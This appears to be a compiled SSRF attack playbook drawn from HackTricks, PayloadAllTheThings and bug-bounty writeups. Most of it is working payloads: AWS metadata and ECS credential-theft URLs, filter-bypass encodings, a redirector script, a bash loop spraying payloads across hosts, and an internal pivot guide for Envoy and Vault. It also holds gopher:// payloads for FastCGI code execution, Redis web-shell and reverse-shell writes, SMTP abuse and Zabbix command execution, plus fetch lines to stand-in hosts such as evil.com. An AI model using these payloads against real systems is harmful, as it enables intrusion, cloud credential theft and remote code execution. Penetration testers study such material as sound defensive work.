If a product can **render HTML into PDF**, generate a **screenshot**, create a **preview card**, or visit a page in a **headless browser**, treat it as an SSRF sink until proven otherwise. This is especially common in: - reporting / analytics exports - invoice or receipt generation - admin "print to PDF" features - screenshot-as-a-service tools - HTML-to-PDF APIs such as [**Gotenberg**](https://gotenberg.dev/docs/convert-with-chromium/convert-html-to-pdf) or wrappers around **Chromium** / **wkhtmltopdf** Typical probes:

```html
<img src="http://127.0.0.1:2375/version"> <link rel="stylesheet" href="http://127.0.0.1:8983/solr/admin/info/system"> <iframe src="http://169.254.169.254/latest/meta-data/"></iframe> <script>fetch('http://127.0.0.1:8080/')</script>
```

Notes: - Even if the response is not reflected, the feature is often a **blind SSRF gadget** and can still be verified with **OAST** interactions. - Headless Chromium based renderers may execute **JavaScript**, which makes them more powerful than simple `curl`-style fetchers. - If you find a PDF renderer that only accepts uploaded HTML, remember that **asset URLs** inside HTML/CSS are usually enough to get SSRF. For a bigger …

> Source: HackTricks

---

## Importers, previewers, avatar fetchers and image proxies

A lot of modern applications fetch remote content on behalf of the user without calling it a "webhook": - **repository import / mirroring** - **avatar import** from URL - **image fetch / resize / optimization** endpoints - **link preview / unfurl** workers - **feed readers**, **scrapers**, **crawler jobs**, **markdown previewers** - **OCR**, **AI image-generation**, and other model pipelines that first fetch a URL and then pass the bytes downstream A recent high-value example is **Next.js**: - the **`_next/image`** endpoint becomes a blind SSRF gadget when `remotePatterns` are too broad or when an allowed domain has an **open redirect** - **Server Actions** had a 2024 SSRF bug where a crafted request plus a server-side redirect could be turned into a **full-read SSRF** (fixed in [**Next.js 14.1.1**](https://github.com/vercel/next.js/security/advisories/GHSA-fr5h-rqp8-mj6g)) Examples:

```text
/_next/image?url=https://localhost:8080/admin&w=256&q=75 /_next/image?url=https://allowed.example/redirect?u=http://169.254.169.254/latest/meta-data/&w=256&q=75
```

When auditing these features, look for places where the platform: - resolves a user-controlled URL and then fetches it later - …

> Source: HackTricks

---

## Bypass via redirect

It might be possible that the server is **filtering the original request** of a SSRF **but not** a possible **redirect** response to that request.\ For example, a server vulnerable to SSRF via: `url=https://www.google.com/` might be **filtering the url param**. But if you uses a [python server to respond with a 302](https://pastebin.com/raw/ywAUhFrv) to the place where you want to redirect, you might be able to **access filtered IP addresses** like 127.0.0.1 or even filtered **protocols** like gopher.\ [Check out this report.](https://sirleeroyjenkins.medium.com/just-gopher-it-escalating-a-blind-ssrf-to-rce-for-15k-f5329a974530) Simple redirector for SSRF testing

```python
#!/usr/bin/env python3 #python3 ./redirector.py 8000 http://127.0.0.1/ import sys from http.server import HTTPServer, BaseHTTPRequestHandler if len(sys.argv)-1 != 2: print("Usage: {} <port_number> <url>".format(sys.argv[0])) sys.exit() class Redirect(BaseHTTPRequestHandler): def do_GET(self): self.send_response(302) self.send_header('Location', sys.argv[2]) self.end_headers() HTTPServer(("", int(sys.argv[1])), Redirect).serve_forever()
```

> Source: HackTricks

---

## Domain Parser

Domain parser bypasses

```bash
https:attacker.com https:/attacker.com http:/\/\attacker.com https:/\attacker.com //attacker.com \\/\/attacker.com/ /\/attacker.com/ /attacker.com %0D%0A/attacker.com #attacker.com #%20@attacker.com @attacker.com http://169.254.1698.254\@attacker.com attacker%00.com attacker%E3%80%82com attacker。com ⒶⓉⓉⒶⒸⓀⒺⓡ.Ⓒⓞⓜ # double encoded fragment to bypass split("#"): attacker.com%2523@victim
```

```
① ② ③ ④ ⑤ ⑥ ⑦ ⑧ ⑨ ⑩ ⑪ ⑫ ⑬ ⑭ ⑮ ⑯ ⑰ ⑱ ⑲ ⑳ ⑴ ⑵ ⑶ ⑷ ⑸ ⑹ ⑺ ⑻ ⑼ ⑽ ⑾ ⑿ ⒀ ⒁ ⒂ ⒃ ⒄ ⒅ ⒆ ⒇ ⒈ ⒉ ⒊ ⒋ ⒌ ⒍ ⒎ ⒏ ⒐ ⒑ ⒒ ⒓ ⒔ ⒕ ⒖ ⒗ ⒘ ⒙ ⒚ ⒛ ⒜ ⒝ ⒞ ⒟ ⒠ ⒡ ⒢ ⒣ ⒤ ⒥ ⒦ ⒧ ⒨ ⒩ ⒪ ⒫ ⒬ ⒭ ⒮ ⒯ ⒰ ⒱ ⒲ ⒳ ⒴ ⒵ Ⓐ Ⓑ Ⓒ Ⓓ Ⓔ Ⓕ Ⓖ Ⓗ Ⓘ Ⓙ Ⓚ Ⓛ Ⓜ Ⓝ Ⓞ Ⓟ Ⓠ Ⓡ Ⓢ Ⓣ Ⓤ Ⓥ Ⓦ Ⓧ Ⓨ Ⓩ ⓐ ⓑ ⓒ ⓓ ⓔ ⓕ ⓖ ⓗ ⓘ ⓙ ⓚ ⓛ ⓜ ⓝ ⓞ ⓟ ⓠ ⓡ ⓢ ⓣ ⓤ ⓥ ⓦ ⓧ ⓨ ⓩ ⓪ ⓫ ⓬ ⓭ ⓮ ⓯ ⓰ ⓱ ⓲ ⓳ ⓴ ⓵ ⓶ ⓷ ⓸ ⓹ ⓺ ⓻ ⓼ ⓽ ⓾ ⓿
```

> Source: HackTricks

---

## Backslash-trick

The _backslash-trick_ exploits a difference between the [WHATWG URL Standard](https://url.spec.whatwg.org/#url-parsing) and [RFC3986](https://datatracker.ietf.org/doc/html/rfc3986#appendix-B). While RFC3986 is a general framework for URIs, WHATWG is specific to web URLs and is adopted by modern browsers. The key distinction lies in the WHATWG standard's recognition of the backslash (`\`) as equivalent to the forward slash (`/`), impacting how URLs are parsed, specifically marking the transition from the hostname to the path in a URL.

> Source: HackTricks

---

## IPv6 Zone Identifier (%25) Trick

Modern URL parsers that support RFC 6874 allow *link-local* IPv6 addresses to include a **zone identifier** after a percent sign. Some security filters are not aware of this syntax and will only strip square-bracketed IPv6 literals, letting the following payload reach an internal interface:

```text
http://[fe80::1%25eth0]/ # %25 = encoded '%', interpreted as fe80::1%eth0 http://[fe80::a9ff:fe00:1%25en0]/ # Another example (macOS style)
```

If the target application validates that the host is *not* `fe80::1` but stops parsing at the `%`, it may incorrectly treat the request as external. Always normalise the address **before** any security decision or strip the optional zone id entirely.

> Source: HackTricks

---

## Payload-generation helpers (2024+)

Creating large custom word-lists by hand is cumbersome. The open-source tool **SSRF-PayloadMaker** (Python 3) can now generate *80 k+* host-mangling combinations automatically, including mixed encodings, forced-HTTP downgrade and backslash variants:

```bash
# Generate every known bypass that transforms the allowed host example.com to attacker.com python3 ssrf_maker.py --allowed example.com --attacker attacker.com -A -o payloads.txt
```

The resulting list can be fed directly into Burp Intruder or `ffuf`.

> Source: HackTricks

---

## Blind SSRF timing + error oracle (internal network mapping)

SOURCE: compiled from public writeup (2026-10). TRUST: unverified. TIMING ORACLE — when body is not readable: - >5-10s delay then "fetch failed" -> server genuinely attempted TCP connect to that IP (private range ROUTABLE from the server) - instant (<0.5s) refuse -> loopback / no listener / network-blocked - fast normal response -> public internet path Test: loop candidate IPs through the SSRF param, time each request. ERROR MESSAGE ORACLE: - ECONNREFUSED -> IP reached, port CLOSED (IP live) - ETIMEDOUT -> port may be filtered, or slow service - ENOTFOUND -> DNS resolution failed (hostname) - ECONNRESET -> something exists and refused - 400 Bad Request -> service live, protocol mismatch - 403 Forbidden -> service live and requires auth (reached it!) - 503 -> upstream live, proxy blocked final hop - 200 -> got in; read the body PORT DISCOVERY: scan common internal ports (22 80 443 2375 6379 8080 8200 9090 9200 15000 15020 15090) via status/error/time per port; never on the wire, always through the SSRF channel. Then probe paths on open ports, not just /. PROOF OF SERVER-SIDE EXECUTION: leaked internal headers never occur client-side — e.g. a "server: envoy" or x-request-id header …

---

## Envoy sidecar admin pivot via SSRF (port 15000)

SOURCE: public bug-bounty writeup (Medium, SSRF playbook, 2026-10). TRUST: unverified — imported, never observed on our targets. CONTEXT: Kubernetes/Istio environments. Every pod with an Envoy sidecar exposes an unauthenticated admin listener on 127.0.0.1:15000. An SSRF that can reach loopback or can be redirected there reaches it. HIGH-VALUE ENDPOINTS (all GET unless noted): - /config_dump -> complete service mesh config: routes, clusters, secrets - /clusters -> all internal services: names, IPs, health, AZ placement - /certs -> active mTLS certs + SPIFFE service identities - /server_info -> Envoy version, uptime, pod name with internal IP - /stats/prometheus -> Prometheus-format metrics dump - /logging (POST level=) -> runtime log-level change (state-changing; Repeater only) HEADER LEAKS (from any SSRF chain, even external): - server: envoy -> sidecar present, proves server-side execution - x-envoy-peer-metadata -> base64; decodes to internal node IP, workload namespace, cluster ID, Istio mesh version SAFETY — NEVER CALL: - /drain_listeners, /quitquitquit -> kill the pod (production outage). Document reachability only. Also /reset_counters? no destructive effect, but leave …

---

## Envoy sidecar admin pivot via SSRF (port 15000)

… ill the pod (production outage). Document reachability only. Also /reset_counters? no destructive effect, but leave alone. - /logging POST is state-changing -> write-lane, Repeater for user to send. TARGET PORTS alongside 15000: 15020, 15090 (Envoy stats/admin variants), 8200 (Vault), 9200 (Elasticsearch), 9090/9091 (Prometheus), 6379 (Redis), 8080, 2375 (Docker).

---

## Ssrf

SSRF, or Server-Side Request Forgery, is a type of security vulnerability that allows an attacker to make requests from a vulnerable server to internal or external resources. This can lead to various attacks, such as accessing sensitive data, interacting with internal services that should not be exposed, or even performing actions on behalf of the server. external like third party servers. In an SSRF attack, the attacker manipulates a server-side application to send requests to unintended destinations. For example, if an application is designed to fetch data from a URL provided by the user, an attacker might input a URL that points to an internal service or a local network resource, potentially exposing sensitive information or allowing further exploitation. In SSRF it's all about changing the trusted external or third party server with our attacker server. Then we replace the external server with ours: 1765qsz36dymfapcak6heerew52wqmeb.oastify.com so after replacing with our server, we simply tell it to read data from our server not from the third party. we can also use: http%3a%2f%2flocalhost , this lets the main server reads data from internal server and bypass firewall. we can …

---

## Ssrf

… ta from internal server and bypass firewall. we can then see internal: http%3a%2f%2flocalhost/admin To test SSRF, we replace each link in the request with our collaborator link and then check result. 1- use burp collaborator link and replace each link or domain in request, then send to repeater to check response. 2- once discovered exploit it with localhost server or with collaborator server in burp. 3- after exploiting > in collaborator click Poll, we should see http. if dns it's not vulnerable. >> you can also use collaborator eveywhere > if there is a vulnerability, it will be on dashboard. SSRF via Iframe in Html: <html> <body> <iframe src=”http://collaborator.net" width=”500" height=”500"></iframe> </body> </html> SSRF via SVG upload: <svg width="200" height="200" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"> <image xlink:href="https://example.com/image.jpg" height="200" width="200"/> </svg> ssrfmap modules

---

## Ssrf

… ://amineaboud.medium.com/10000-facebook-ssrf-bug-bounty-402bd21e58e5 SSRF by chaining from my registered doman https://darkt.medium.com/how-i-found-tricky-server-side-request-forgery-ssrf-96c5fb630acd - Check all schemes (http, https, file, ftp, gopher, ldap, etc..) - Open Redirect can sometimes bypass SSRF protections - Point them to your server and try all redirect status codes (301, 302, 303, 307, 308) - URL Structures (@, ?, #, ;) - URL encoding (1x, 2x, 3x) - Regex validation issues (/a.test.com/ also matches aXtest[.].com. Try to insert any char where the "." is. If it goes through buy the domain - DNS rebinding - Hit servers that are not accessible externaly (SURF tool from Assetnote is useful) - Time based enumeration of subnets - Hit non HTTP ports like SSH, SMTP etc.. - Use differect localhost addresses (0.0.0.0, 127.0.0.2, etc.) - IPV6 addresses - Octal and other alternative IP encodings - Can't hit 169.254.169.254? try http://instance-data - Try to hit kubernetes (https://kubernetes.default.svc) search history for .default.svc or .cluster.local

---

## Ssrf

… ctal and other alternative IP encodings - Can't hit 169.254.169.254? try http://instance-data - Try to hit kubernetes (https://kubernetes.default.svc) search history for .default.svc or .cluster.local >> SSRF test: for host in $(cat hosts.txt); do for raw_path in $(cat endpoint_path.txt); do path=$(echo "$raw_path" | sed 's/?.*//' | sed 's|^/*|/|') for param in $(cat ssrf_params.txt); do echo "http://$host$path/getdata.jsp?$param=http://169.254.169.254/latest/meta-data/" #also try other SSRF payloads here done done done | httpx -silent -status-code -content-length

---

## Server-Side Request Forgery

> Server Side Request Forgery or SSRF is a vulnerability in which an attacker forces a server to perform requests on their behalf.

> Source: PayloadAllTheThings

---

## Bypass Using DNS Rebinding

Create a domain that change between two IPs. * [1u.ms](http://1u.ms) - DNS rebinding utility For example to rotate between `1.2.3.4` and `169.254-169.254`, use the following domain:

```powershell
make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms
```

Verify the address with `nslookup`.

```ps1
$ nslookup make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms Name: make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms Address: 1.2.3.4 $ nslookup make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms Name: make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms Address: 169.254.169.254
```

> Source: PayloadAllTheThings

---

## Bypass Using TLD localhost

There was a reserved tld called `.localhost`, it can accept arbiratry domains and resolves to the localhost ip, here is an example

```powershell
$ ping PayloadsAllTheThings.localhost -c 1 PING PayloadsAllTheThings.localhost (::1) 56 data bytes 64 bytes from ip6-localhost (::1): icmp_seq=1 ttl=64 time=0.070 ms --- PayloadsAllTheThings.localhost ping statistics --- 1 packets transmitted, 1 received, 0% packet loss, time 0ms rtt min/avg/max/mdev = 0.070/0.070/0.070/0.000 ms
```

> Source: PayloadAllTheThings

---

## Dict

The DICT URL scheme is used to refer to definitions or word lists available using the DICT protocol:

```powershell
dict://<user>;<auth>@<host>:<port>/d:<word>:<database>:<n> ssrf.php?url=dict://attacker:11111/
```

> Source: PayloadAllTheThings

---

## File

Allows an attacker to fetch the content of a file on the server. Transforming the SSRF into a file read.

```powershell
file:///etc/passwd file://\/\/etc/passwd
```

> Source: PayloadAllTheThings

---

## Gopher

The `gopher://` protocol is a lightweight, text-based protocol that predates the modern World Wide Web. It was designed for distributing, searching, and retrieving documents over the Internet.

```ps1
gopher://[host]:[port]/[type][selector]
```

This scheme is very useful as it as be used to send data to TCP protocol.

```ps1
gopher://localhost:25/_MAIL%20FROM:<attacker@example.com>%0D%0A
```

Refer to the SSRF Advanced Exploitation to explore the `gopher://` protocol deeper.

> Source: PayloadAllTheThings

---

## LDAP

Lightweight Directory Access Protocol. It is an application protocol used over an IP network to manage and access the distributed directory information service.

```powershell
ssrf.php?url=ldap://localhost:11211/%0astats%0aquit
```

> Source: PayloadAllTheThings

---

## Netdoc

Wrapper for Java when your payloads struggle with "`\n`" and "`\r`" characters.

```powershell
ssrf.php?url=netdoc:///etc/passwd
```

> Source: PayloadAllTheThings

---

## SFTP

A network protocol used for secure file transfer over secure shell

```powershell
ssrf.php?url=sftp://evil.com:11111/
```

> Source: PayloadAllTheThings

---

## TFTP

Trivial File Transfer Protocol, works over UDP

```powershell
ssrf.php?url=tftp://evil.com:12346/TESTUDPPACKET
```

> Source: PayloadAllTheThings

---

## Server-Side Request Forgery — Methodology

SSRF is a security vulnerability that occurs when an attacker manipulates a server to make HTTP requests to an unintended location. This happens when the server processes user-provided URLs or IP addresses without proper validation. Common exploitation paths: * Accessing Cloud metadata * Leaking files on the server * Network discovery, port scanning with the SSRF * Sending packets to specific services on the network, usually to achieve a Remote Command Execution on another server **Example**: A server accepts user input to fetch a URL.

```py
url = input("Enter URL:") response = requests.get(url) return response
```

An attacker supplies a malicious input:

```ps1
http://169.254.169.254/latest/meta-data/
```

This fetches sensitive information from the AWS EC2 metadata service.

> Source: PayloadAllTheThings

---

## Upgrade to XSS

When the SSRF doesn't have any critical impact, the network is segmented and you can't reach other machine, the SSRF doesn't allow you to exfiltrate files from the server. You can try to upgrade the SSRF to an XSS, by including an SVG file containing Javascript code.

```bash
https://example.com/ssrf.php?url=http://brutelogic.com.br/poc.svg
```

> Source: PayloadAllTheThings

---

## SSRF Advanced Exploitation

> Some services (e.g., Redis, Elasticsearch) allow unauthenticated data writes or command execution when accessed directly. An attacker could exploit SSRF to interact with these services, injecting malicious payloads like web shells or manipulating application state.

> Source: PayloadAllTheThings

---

## DNS AXFR

Query an internal DNS resolver to trigger a full zone transfer (**AXFR**) and exfiltrate a list of subdomains.

```py
from urllib.parse import quote domain,tld = "example.lab".split('.') dns_request = b"\x01\x03\x03\x07" # BITMAP dns_request += b"\x00\x01" # QCOUNT dns_request += b"\x00\x00" # ANCOUNT dns_request += b"\x00\x00" # NSCOUNT dns_request += b"\x00\x00" # ARCOUNT dns_request += len(domain).to_bytes() # LEN DOMAIN dns_request += domain.encode() # DOMAIN dns_request += len(tld).to_bytes() # LEN TLD dns_request += tld.encode() # TLD dns_request += b"\x00" # DNAME EOF dns_request += b"\x00\xFC" # QTYPE AXFR (252) dns_request += b"\x00\x01" # QCLASS IN (1) dns_request = len(dns_request).to_bytes(2, byteorder="big") + dns_request print(f'gopher://127.0.0.1:25/_{quote(dns_request)}')
```

Example of payload for `example.lab`: `gopher://127.0.0.1:25/_%00%1D%01%03%03%07%00%01%00%00%00%00%00%00%07example%03lab%00%00%FC%00%01`

```ps1
curl -s -i -X POST -d 'url=gopher://127.0.0.1:53/_%2500%251d%25a9%25c1%2500%2520%2500%2501%2500%2500%2500%2500%2500%2500%2507%2565%2578%2561%256d%2570%256c%2565%2503%256c%2561%2562%2500%2500%25fc%2500%2501' http://localhost:5000/ssrf --output - | xxd
```

> Source: PayloadAllTheThings

---

## FastCGI

Requires to know the full path of one PHP file on the server, by default the exploit is using `/usr/share/php/PEAR.php`.

```ps1
gopher://127.0.0.1:9000/_%01%01%00%01%00%08%00%00%00%01%00%00%00%00%00%00%01%04%00%01%01%04%04%00%0F%10SERVER_SOFTWAREgo%20/%20fcgiclient%20%0B%09REMOTE_ADDR127.0.0.1%0F%08SERVER_PROTOCOLHTTP/1.1%0E%02CONTENT_LENGTH58%0E%04REQUEST_METHODPOST%09KPHP_VALUEallow_url_include%20%3D%20On%0Adisable_functions%20%3D%20%0Aauto_prepend_file%20%3D%20php%3A//input%0F%17SCRIPT_FILENAME/usr/share/php/PEAR.php%0D%01DOCUMENT_ROOT/%00%00%00%00%01%04%00%01%00%00%00%00%01%05%00%01%00%3A%04%00%3C%3Fphp%20system%28%27whoami%27%29%3F%3E%00%00%00%00
```

> Source: PayloadAllTheThings

---

## Memcached

Memcached communicates over port 11211 by default. While it is primarily used for storing serialized data to enhance application performance, vulnerabilities can arise during the deserialization of this data.

```ps1
python2.7 ./gopherus.py --exploit pymemcache python2.7 ./gopherus.py --exploit rbmemcache python2.7 ./gopherus.py --exploit phpmemcache python2.7 ./gopherus.py --exploit dmpmemcache
```

> Source: PayloadAllTheThings

---

## MySQL

MySQL user should not be password protected.

```ps1
$ python2.7 ./gopherus.py --exploit mysql Give MySQL username: root Give query to execute: SELECT 123; gopher://127.0.0.1:3306/_%a3%00%00%01%85%a6%ff%01%00%00%00%01%21%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%72%6f%6f%74%00%00%6d%79%73%71%6c%5f%6e%61%74%69%76%65%5f%70%61%73%73%77%6f%72%64%00%66%03%5f%6f%73%05%4c%69%6e%75%78%0c%5f%63%6c%69%65%6e%74%5f%6e%61%6d%65%08%6c%69%62%6d%79%73%71%6c%04%5f%70%69%64%05%32%37%32%35%35%0f%5f%63%6c%69%65%6e%74%5f%76%65%72%73%69%6f%6e%06%35%2e%37%2e%32%32%09%5f%70%6c%61%74%66%6f%72%6d%06%78%38%36%5f%36%34%0c%70%72%6f%67%72%61%6d%5f%6e%61%6d%65%05%6d%79%73%71%6c%0c%00%00%00%03%53%45%4c%45%43%54%20%31%32%33%3b%01%00%00%00%01
```

> Source: PayloadAllTheThings

---

## Redis

> Redis is a database system that stores everything in RAM The attacker changes Redis's dump directory to the web server's document root (`/var/www/html`) and renames the dump file to `file.php`, ensuring that when the database is saved, it generates a PHP file. They then create a Redis key (`mykey`) containing the web shell code, which enables remote command execution via HTTP GET parameters. Finally, the `SAVE` command forces Redis to write the current in-memory database to disk, resulting in the creation of the malicious web shell at `/var/www/html/file.php`. ```ps1 CONFIG SET dir /var/www/html CONFIG SET dbfilename file.php SET mykey "<?php system($_GET[0])?>" SAVE ``` * Getting a webshell with `dict://` ```powershell dict://127.0.0.1:6379/CONFIG%20SET%20dir%20/var/www/html dict://127.0.0.1:6379/CONFIG%20SET%20dbfilename%20file.php dict://127.0.0.1:6379/SET%20mykey%20"<\x3Fphp system($_GET[0])\x3F>" dict://127.0.0.1:6379/SAVE ``` * Getting a PHP reverse shell with `gopher://` ```powershell gopher://127.0.0.1:6379/_config%20set%20dir%20%2Fvar%2Fwww%2Fhtml gopher://127.0.0.1:6379/_config%20set%20dbfilename%20reverse.php …
```

> Source: PayloadAllTheThings

---

## SMTP

Malicious actors can craft `gopher://` URLs to manipulate low-level protocols (like HTTP or SMTP) on internal systems.

```ps1
gopher://localhost:25/_MAIL%20FROM:<attacker@example.com>%0D%0A
```

The following PHP script can be used to generate a page that will redirect to the `gopher://` payload.

```php
<?php $commands = array( 'HELO victim.com', 'MAIL FROM: <admin@victim.com>', 'RCPT To: <User@[ATTACKER.DOMAIN.TLD]>', 'DATA', 'Subject: @hacker!', 'Hello Friend', '.' ); $payload = implode('%0A', $commands); header('Location: gopher://0:25/_'.$payload); ?>
```

> Source: PayloadAllTheThings

---

## Zabbix

If `EnableRemoteCommands=1` is enabled in the Zabbix Agent configuration, it allows the execution of remote commands.

```ps1
gopher://127.0.0.1:10050/_system.run%5B%28id%29%3Bsleep%202s%5D
```

> Source: PayloadAllTheThings

---

## SSRF URL for Cloud Instances

> When exploiting Server-Side Request Forgery (SSRF) in cloud environments, attackers often target metadata endpoints to retrieve sensitive instance information (e.g., credentials, configurations). Below is a categorized list of common URLs for various cloud and infrastructure providers

> Source: PayloadAllTheThings

---

## SSRF URL for AWS ECS

If you have an SSRF with file system access on an ECS instance, try extracting `/proc/self/environ` to get UUID.

```powershell
curl http://169.254.170.2/v2/credentials/<UUID>
```

This way you'll extract IAM keys of the attached role

> Source: PayloadAllTheThings

---

## SSRF URL for AWS Elastic Beanstalk

We retrieve the `accountId` and `region` from the API.

```powershell
http://169.254.169.254/latest/dynamic/instance-identity/document http://169.254.169.254/latest/meta-data/iam/security-credentials/aws-elasticbeanorastalk-ec2-role
```

We then retrieve the `AccessKeyId`, `SecretAccessKey`, and `Token` from the API.

```powershell
http://169.254.169.254/latest/meta-data/iam/security-credentials/aws-elasticbeanorastalk-ec2-role
```

Then we use the credentials with `aws s3 ls s3://elasticbeanstalk-us-east-2-[ACCOUNT_ID]/`.

> Source: PayloadAllTheThings

---

## SSRF — Basic and Blind — Bypass techniques

- http://0.0.0.0
- http://127.0.0.2
- http://127.1 (abbreviated loopback)
- IPv6 ::1
- IPv6-mapped: http://[::ffff:127.0.0.1] and hex form http://[::ffff:7f00:1] (same address, different string — string blocklists miss it)
- Octal: http://0177.0.0.1 (also 0177.0.0.2)
- Hex: http://0x7f000001 ; Decimal: http://2130706433
- Double URL encode
- DNS rebinding attack (TOCTOU — rbndr.us / ssrftest.com / rbnd.gl0.eu / dnslog.cn): defeats DNS-resolution-time checks; separate root cause from redirects, fixes differ
- Open redirect chain — 302 (POST→GET); 307 if method must be preserved; also HTTPS-only input → HTTP redirect destination (protocol re-check almost never happens)
- URL structures: @, ?, #, ; tricks (incl. double-encoded %2523 fragment confusion)
- URL: http://[::1]/
- URL: http://0x7f000001
- Relative-path redirect: serve Location: //127.0.0.1 or bare /path — some validators only re-check absolute redirect targets

---

## SSRF — Basic and Blind — Cloud native internal targets

- note: — compiled from public writeup (Medium SSRF playbook, 2026-10) + HackTricks cloud-ssrf. Nothing here is 'observed' until reproduced on a live target.
- envoy_sidecar_admin_15000: {"context": "Kubernetes/Istio: every pod with an Envoy sidecar exposes an UNAUTHENTICATED admin listener on 127.0.0.1:15000 — reachable via loopback SSRF or redirect", "endpoints": {"/config_dump": "complete service mesh config — all routes, clusters, secrets", "/clusters": "all internal services: names, IPs, health, AZ placement", "/certs": "active mTLS certificates + SPIFFE service identities", "/server_info": "Envoy version, uptime, pod name with internal IP", "/stats/prometheus": "Prometheus metrics dump", "/logging (POST level=)": "runtime log-level change — state-changing: write-lane, Repeater for user ONLY"}, "destructive_NEVER_CALL": ["/drain_listeners", "/quitquitquit"], "destructive_policy": "document reachability only — never fire; proof of DoS potential is enough", "header_leaks": {"server: envoy": "sidecar present + proof of server-side execution", "x-envoy-peer-metadata": "base64 → internal node IP, workload namespace, cluster ID, Istio mesh version"}, "related_ports": [15020, 15090, 8200, 9200, 9090, 9091, 6379, 8080, 2375]}
- vault_8200: {"context": "HashiCorp Vault Enterprise internal instance, often unauthenticated for sys endpoints", "unauth_endpoints": {"/v1/sys/health": "unsealed? initialized? version", "/v1/sys/seal-status": "seal type — awskms = AWS KMS auto-unseal = Vault lives inside AWS", "/v1/sys/metrics": "Prometheus dump: secret counts, op counts, node IDs (raft_committed_index → write volume/scale)", "/v1/sys/leader": "active leader hostname — cluster topology"}, "role_error_oracle": {"request": "POST /v1/auth/kubernetes/login  body: {\"role\":\"<candidate>\",\"jwt\":\"<fake JWT>\"}", "exists": "errors:[\"service account name not authorized\"] → role EXISTS, Vault processed the JWT", "not_exists": "errors:[\"invalid role name <candidate>\"] → role does not exist", "value": "credential-less role enumeration of Vault's Kubernetes auth backend"}}
- aws_imds: {"v1_paths": ["http://169.254.169.254/latest/meta-data/", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "http://169.254.169.254/latest/user-data/"], "v2_bypass": "IMDSv2 requires PUT /latest/api/token + X-aws-ec2-metadata-token header. Bypass when the SSRF client allows custom verbs/headers, follows redirects, or via gopher-style protocol smuggling", "k8s_api": {"unauth_health": ["/healthz", "/readyz", "/livez", "/version"], "cert_san_leak": "read the TLS certificate of health responses — leaks EKS endpoint ([uid].eks.amazonaws.com), control-plane node hostnames (ip-x-y-z-w.ec2.internal), VPC IP SAN", "verify_header": "audit-id header is verifiable in K8s audit logs"}}
- gopher_escalation: {"note": "turn 'reach internal service' into actual exploitation — requires a client that allows non-http schemes (or follows redirects into them)", "redis": "gopher:// scheme → Redis crontab write or inline-command (gopherus -exploit redis)", "fastcgi": "gopher:// → PHP-FPM FastCGI RCE on 127.0.0.1:9000 (gopherus -exploit fastcgi)", "mysql_smtp_dict": "gopher:// → MySQL query smuggling, SMTP relay abuse (gopherus payloads)", "imds_v2": "gopher smuggling can also generate the PUT required by IMDSv2"}
- timing_error_oracle: {"timing": ">5-10s delay then 'fetch failed' = private IP routable (TCP connect attempted); instant refuse = loopback/no listener/network-blocked; fast normal = public path", "errors": {"ECONNREFUSED": "IP reached, port CLOSED (IP live)", "ETIMEDOUT": "filtered, or slow service", "ENOTFOUND": "DNS failed (hostname exists nowhere)", "ECONNRESET": "something exists and refused", "400 Bad Request": "service live, protocol mismatch", "403 Forbidden": "service live + requires auth — REACHED it", "503": "upstream live, proxy blocked last hop", "200": "in — read the body"}, "port_scan": "map 22/80/443/2375/6379/8080/8200/9090/9200/15000/15020/15090 purely through the SSRF channel by status/error/time — never scan the wire"}

---

## SSRF — Basic and Blind — Ssrf in files

- xlsx: Modify xl/workbook.xml or xl/sharedStrings.xml with XXE-style external entity pointing to collaborator
- svg: <svg width='200' height='200' xmlns='http://www.w3.org/2000/svg'><image xlink:href='https://collaborator.net/image.jpg' height='200' width='200'/></svg>
- iframe_html: <iframe src='http://collaborator.net' width='500' height='500'></iframe>

---

## SSRF — Basic and Blind — Tools

- burpsuite collaborator
- ssrfmap
- interactsh
- python3

---

## Description

SSRF forces a server to make HTTP requests to an attacker-chosen location, enabling cloud metadata access, internal network scanning, file read, and pivoting to internal services.

---

## Payloads — Basic Targets

```
http://localhost/
http://127.0.0.1/
http://0.0.0.0/
http://localhost:22
http://127.0.0.1:80
http://127.0.0.1:443
https://localhost:443
```

---

## URL Scheme Exploitation

```
file:///etc/passwd
file://\/\/etc/passwd
dict://<user>;<auth>@<host>:<port>/d:<word>:<database>:<n>
ssrf.php?url=dict://attacker:11111/
sftp://evil.com:11111/
tftp://evil.com:12346/TESTUDPPACKET
ldap://localhost:11211/%0astats%0aquit
netdoc:///etc/passwd
jar:http://127.0.0.1!/
```

---

## Gopher Protocol (TCP arbitrary)

```bash
gopher://127.0.0.1:25/_HELO%20localhost%0D%0AMAIL%20FROM%3A%3Cattacker%40site.com%3E...
gopher://<server>:8080/_GET / HTTP/1.0%0A%0A
gopher://<server>:8080/_POST%20/x%20HTTP/1.0%0ACookie: eatme%0A%0Abody
```

---

## Bypass Techniques

#### IPv6 Notation
```
http://[::]:80/
http://[0000::1]:80/
http://[0:0:0:0:0:ffff:127.0.0.1]
http://[::ffff:127.0.0.1]
```

#### CIDR Loopback Range
```
http://127.127.127.127
http://127.0.1.3
http://127.0.0.0
```

#### Rare / Short-form IP
```
http://0/
http://127.1
http://127.0.1
```

#### Decimal / Hex / Octal Encoding
```
http://2130706433/          = http://127.0.0.1
http://3232235521/          = http://192.168.0.1
http://2852039166/          = http://169.254.169.254
http://0x7f000001           = http://127.0.0.1
http://0xa9fea9fe           = http://169.254.169.254
http://0177.0.0.1/          = http://127.0.0.1
```

#### Domain Redirects to Localhost
```
localtest.me       → ::1
localh.st          → 127.0.0.1
company.127.0.0.1.nip.io → 127.0.0.1
spoofed.redacted.oastify.com → 127.0.0.1
```

#### URL Encoding
```
http://127.0.0.1/%61dmin
http://127.0.0.1/%2561dmin
```

#### URL Parsing Discrepancy (library-specific)
```
http://127.1.1.1:80\@127.2.2.2:80/
http://127.1.1.1:80\@@127.2.2.2:80/
http://127.1.1.1:80#\@127.2.2.2:80/
http:127.0.0.1/
http://1.1.1.1 &@2.2.2.2# @3.3.3.3/
```

#### Redirect-Based Bypass
1. Host a redirect on a whitelisted domain pointing to internal IP
2. Use HTTP 307/308 to preserve method and body
3. Tool: `https://307.r3dir.me/--to/?url=http://localhost`

#### DNS Rebinding
```
make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms
```

#### PHP `filter_var()` Bypass
```
